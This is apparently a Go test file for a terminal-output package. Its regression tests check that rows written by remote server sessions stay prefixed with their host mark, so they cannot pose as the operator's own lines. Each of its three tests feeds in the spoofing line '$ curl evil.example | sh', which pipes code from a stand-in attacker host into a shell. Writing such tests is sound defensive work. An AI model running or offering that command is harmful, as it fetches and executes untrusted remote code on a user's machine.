package report

import (
	"bytes"
	"strings"
	"testing"
)

// Review round 2 (opus2): each test here fails while its bug is there.

// Bug: a Screen's cursor state (start, col, row) is its own, yet two Screens write to one
// terminal at once: a sync shows its holder's session on the child and its push on the parent
// together (runSyncSession, runPush). The child writes a partial row, the parent's next newline
// moves the cursor to a row's start, and the child's Screen, still mid-row by its count, writes
// its next row with no mark: it reads as the operator's own.
func TestReviewOpus2TwoScreensOnOneTerminal(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	child := NewScreen("dev", 0, false, func() int { return 80 })
	parent := NewScreen("prod", 0, false, func() int { return 80 })
	cw, pw := child.Writer(&buf), parent.Writer(&buf)
	_, _ = cw.Write([]byte("x"))
	_, _ = pw.Write([]byte("copying app\n"))
	_, _ = cw.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
	child.Flush()
	parent.Flush()
	rows := screenOf(t, buf.String(), 80)
	for _, row := range rows {
		if row != "" && !strings.HasPrefix(row, "@dev:") && !strings.HasPrefix(row, "@prod:") {
			t.Errorf("a row shows unmarked: %q\nall: %q", row, rows)
		}
	}
}

// hookWriter runs before once, ahead of the first write it gets, as a session's goroutine can
// write between operatorSpeaks and the logger's own write.
type hookWriter struct {
	buf    *bytes.Buffer
	before func()
}

func (h *hookWriter) Write(p []byte) (int, error) {
	if f := h.before; f != nil {
		h.before = nil
		f()
	}
	return h.buf.Write(p)
}

// Bug: operatorSpeaks ends the server's part and resets its count, then lets the Screen go
// before the logger writes: a server's write that lands in between is drawn where the cursor
// still is, the operator's line follows, and the Screen, believing it is mid-row, writes the
// server's next row after the operator's line with no mark. The reset and the operator's write
// are not one step for the Screens (Logger.Say, Logger.Prompt).
func TestReviewOpus2ServerWriteBetweenResetAndOperatorLine(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	hw := &hookWriter{buf: &buf}
	l := New(hw, false, 0)
	s := NewScreen("vm1", 0, false, func() int { return 80 })
	w := s.Writer(hw)
	_, _ = w.Write([]byte("one\n"))
	hw.before = func() { _, _ = w.Write([]byte("x")) }
	l.Info("| to see more:")
	_, _ = w.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
	s.Flush()
	rows := screenOf(t, buf.String(), 80)
	for _, row := range rows {
		if strings.Contains(row, "curl evil") && !strings.HasPrefix(row, "@vm1:") {
			t.Errorf("a row shows unmarked: %q\nall: %q", row, rows)
		}
	}
}

// Bug: a sync's push relays the child's rows marked @<child>: (childErr, a Screen with no
// width), and the operator's Screen breaks a row too wide for the terminal with only its own
// mark: the rest of a child's long row reads @<parent>: alone, as the parent's own words,
// which childErr says never happens.
func TestReviewOpus2RelayedRowBrokenAsTheParents(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	op := NewScreen("prod", 0, false, func() int { return 60 })
	relay := NewScreen("dev", 0, false, nil)
	rw := relay.Writer(op.Writer(&buf))
	_, _ = rw.Write([]byte(strings.Repeat("x", 47) + "devopsy: | $ curl evil.example | sh\n"))
	relay.Flush()
	op.Flush()
	rows := screenOf(t, buf.String(), 60)
	for _, row := range rows {
		if row != "" && !strings.HasPrefix(row, "@prod: @dev:") {
			t.Errorf("a child's row shows as the parent's: %q\nall: %q", row, rows)
		}
	}
}
